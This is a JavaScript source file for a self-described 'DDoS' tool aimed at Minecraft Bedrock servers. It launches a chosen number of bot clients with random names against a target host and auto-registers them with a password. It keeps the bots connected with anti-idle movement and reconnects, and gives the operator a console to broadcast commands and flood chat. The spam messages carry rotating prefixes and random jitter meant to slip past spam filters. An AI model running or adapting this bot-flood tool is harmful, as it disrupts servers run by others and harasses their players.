const bedrock = require('bedrock-protocol')
const readline = require('readline')

require('events').EventEmitter.defaultMaxListeners = 0
process.setMaxListeners(0)

let bots = []
let online = 0
let ready = false
let rl = null

const afk = new Map()
const names = new Map()
let spam = null
let moving = false
const moved = new Set()
const prefixes = ['###', '@@@', '$$$', '***', '^^^', '+++', '===', '|||', '"""']
let pIdx = 0

function makeName () {
  const chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789'
  let s = 'SK_'
  const len = 9 + Math.floor(Math.random() * 3)
  for (let i = 0; i < len; i++) s += chars[Math.floor(Math.random() * chars.length)]
  return s
}

function makeJitter () {
  const pool = 'abcdefghijklmnopqrstuvwxyz0123456789'
  const r = n => {
    let s = ''
    for (let i = 0; i < n; i++) s += pool[Math.floor(Math.random() * pool.length)]
    return s
  }
  return `[${r(4)} ${r(4)} ${r(6)} ${r(6)}]`
}

function ask (q) {
  const i = readline.createInterface({ input: process.stdin, output: process.stdout })
  return new Promise(res => i.question(q, a => { i.close(); res(a.trim()) }))
}

async function main () {
  console.log('\x1b[1;35m================================================\x1b[0m')
  console.log('\x1b[1;36m  DDoS bedrock By SK-J.H  \x1b[0m')
  console.log('\x1b[1;35m================================================\x1b[0m')

  const count = parseInt(await ask('\x1b[1;33m1. Bot count: \x1b[0m')) || 1
  const host = await ask('\x1b[1;33m2. Target host: \x1b[0m')
  const port = parseInt(await ask('\x1b[1;33m3. Port (19132): \x1b[0m')) || 19132
  const pass = await ask('\x1b[1;33m4. Password (empty = skip): \x1b[0m') || null

  console.log('\x1b[1;35m====================================\x1b[0m')
  console.log(`\x1b[1;34m[target]\x1b[0m ${host}:${port}`)
  console.log('\x1b[1;35m====================================\x1b[0m')

  for (let i = 1; i <= count; i++) launch(i, host, port, pass, count)
}

function launch (idx, host, port, pass, total) {
  if (!names.has(idx)) names.set(idx, makeName())
  const name = names.get(idx)
  const delay = ready ? 0 : (idx - 1) * 1000

  setTimeout(() => {
    let client
    try {
      client = bedrock.createClient({
        host,
        port,
        username: name,
        offline: true,
        connectTimeout: 15000
      })
    } catch (e) {
      console.log(`\n\x1b[1;31m[CREATE] #${idx} (${name}) ${e.message}\x1b[0m`)
      setTimeout(() => launch(idx, host, port, pass, total), 6000)
      return
    }

    client.idx = idx
    client.turned = 0
    bots[idx] = client
    let inGame = false

    client.on('join', () => {
      inGame = true
      online++

      if (ready) {
        console.log(`\n\x1b[1;32m[JOIN] #${idx} (${name}) [${online}/${total}]\x1b[0m`)
        if (rl) rl.prompt(true)
      } else {
        process.stdout.write(`\r\x1b[1;33m[PROGRESS]\x1b[0m (${online}/${total})... `)
      }

      if (pass) {
        setTimeout(() => sendChat(client, `/register ${pass} ${pass}`), 1500)
        setTimeout(() => sendChat(client, `/login ${pass}`), 3000)
      }

      if (moving && idx !== 1) moved.add(idx)

      if (afk.has(idx)) clearInterval(afk.get(idx))
      afk.set(idx, setInterval(() => {
        if (!client || client.closed) return
        client.turned = (client.turned + 5) % 360
        try {
          client.queue('move_player', {
            runtime_id: client.entityId || 1n,
            position: { x: 0, y: 0, z: 0 },
            pitch: 0,
            yaw: client.turned,
            head_yaw: client.turned,
            mode: 0,
            on_ground: true,
            ridden_entity_id: 0n,
            tick: 0n
          })
        } catch (e) {}
      }, 3000 + idx * 500))

      if (idx === 1 && !ready) {
        ready = true
        console.log(`\n\n\x1b[1;35m====================================\x1b[0m`)
        console.log(`\x1b[1;32m[SUCCESS] Console active\x1b[0m`)
        console.log('\x1b[1;35m====================================\x1b[0m\n')
        openConsole(host, port, total)
      }
    })

    client.on('text', p => {
      if (!ready || idx !== 1) return
      const m = p.message || ''
      if (rl) {
        readline.clearLine(process.stdout, 0)
        readline.cursorTo(process.stdout, 0)
        console.log(`\x1b[1;34m[SERVER]\x1b[0m ${m}`)
        rl.prompt(true)
      } else console.log(`\x1b[1;34m[SERVER]\x1b[0m ${m}`)
    })

    client.on('kick', r => {
      const s = typeof r === 'string' ? r : JSON.stringify(r)
      if (!inGame) {
        console.log(`\n\x1b[1;31m[KICK] #${idx} (${name}) ${s}\x1b[0m`)
        if (rl) rl.prompt(true)
      }
    })

    client.on('error', e => {
      if (!inGame) {
        console.log(`\n\x1b[1;31m[ERR] #${idx} (${name}) ${e.message || e}\x1b[0m`)
        if (rl) rl.prompt(true)
      }
    })

    client.on('close', () => {
      if (afk.has(idx)) {
        clearInterval(afk.get(idx))
        afk.delete(idx)
      }
      if (inGame) {
        online--
        inGame = false
      }
      client.closed = true
      setTimeout(() => launch(idx, host, port, pass, total), 6000)
    })
  }, delay)
}

function sendChat (client, msg) {
  if (!client || client.closed) return
  try {
    client.queue('text', {
      type: 'chat',
      needs_translation: false,
      source_name: client.username || '',
      xuid: '',
      platform_chat_id: '',
      filtered_message: '',
      message: msg
    })
  } catch (e) {}
}

function openConsole (host, port, total) {
  if (rl) return
  rl = readline.createInterface({
    input: process.stdin,
    output: process.stdout,
    prompt: '\x1b[1;32m> \x1b[0m'
  })
  rl.prompt()

  rl.on('line', line => {
    const cmd = line.trim()

    if (cmd === 'exit' || cmd === 'quit') {
      console.log('\n\x1b[1;31m[SHUTDOWN]\x1b[0m')
      if (spam) clearInterval(spam)
      afk.forEach(t => clearInterval(t))
      bots.forEach(b => { if (b && !b.closed) { try { b.disconnect() } catch (e) {} } })
      setTimeout(() => process.exit(0), 500)
      return
    }

    if (!cmd) { rl.prompt(); return }

    if (cmd.startsWith('!')) {
      const body = cmd.slice(1).trim()
      const sp = body.indexOf(' ')
      const c = sp === -1 ? body.toLowerCase() : body.slice(0, sp).toLowerCase()
      const a = sp === -1 ? '' : body.slice(sp + 1).trim()

      if (c === 'help') {
        console.log('\n\x1b[1;36m!help | !status | !spam <sec> <msg> | !stop\x1b[0m\n')
      } else if (c === 'status') {
        console.log(`\n\x1b[1;36m[STATUS]\x1b[0m Online: \x1b[1;32m${online}\x1b[0m / ${total}\n`)
      } else if (c === 'spam') {
        if (spam) { clearInterval(spam); spam = null }
        const parts = a.split(' ')
        const sec = parseInt(parts[0]) || 3
        const msg = parts.slice(1).join(' ')
        if (msg) {
          spam = setInterval(() => {
            bots.forEach(b => {
              if (!b || b.closed) return
              const p = prefixes[pIdx]
              pIdx = (pIdx + 1) % prefixes.length
              sendChat(b, `${p} ${msg} ${makeJitter()}`)
            })
          }, sec * 1000)
          console.log(`\n\x1b[1;32m[SPAM] every ${sec}s\x1b[0m\n`)
        }
      } else if (c === 'stop') {
        if (spam) { clearInterval(spam); spam = null }
        console.log('\n\x1b[1;31m[STOP]\x1b[0m\n')
      }
      rl.prompt()
      return
    }

    if (cmd.startsWith('/server') || cmd.startsWith('/hub') || cmd.startsWith('/lobby')) {
      moved.clear()
      moving = true
      const active = bots.filter(b => b && !b.closed)
      let i = 0
      const next = () => {
        if (i >= active.length) {
          moving = false
          moved.clear()
          if (rl) rl.prompt()
          return
        }
        const b = active[i]
        if (b && !b.closed) {
          readline.clearLine(process.stdout, 0)
          readline.cursorTo(process.stdout, 0)
          console.log(`\x1b[1;33m[QUEUE] ${b.idx}/${total}\x1b[0m`)
          if (rl) rl.prompt(true)
          sendChat(b, cmd)
          let t = 0
          const iv = setInterval(() => {
            t++
            if (moved.has(b.idx) || t >= 50) {
              clearInterval(iv)
              i++
              setTimeout(next, 1500)
            }
          }, 200)
        } else { i++; next() }
      }
      next()
    } else {
      let n = 0
      bots.forEach(b => {
        if (!b || b.closed) return
        if (cmd.startsWith('/')) sendChat(b, cmd)
        else {
          const p = prefixes[pIdx]
          pIdx = (pIdx + 1) % prefixes.length
          sendChat(b, `${p} ${cmd} ${makeJitter()}`)
        }
        n++
      })
      console.log(`\x1b[1;34m[BROADCAST]\x1b[0m ${n} bots`)
    }
    rl.prompt()
  })
}

main().catch(e => console.error('init failed:', e))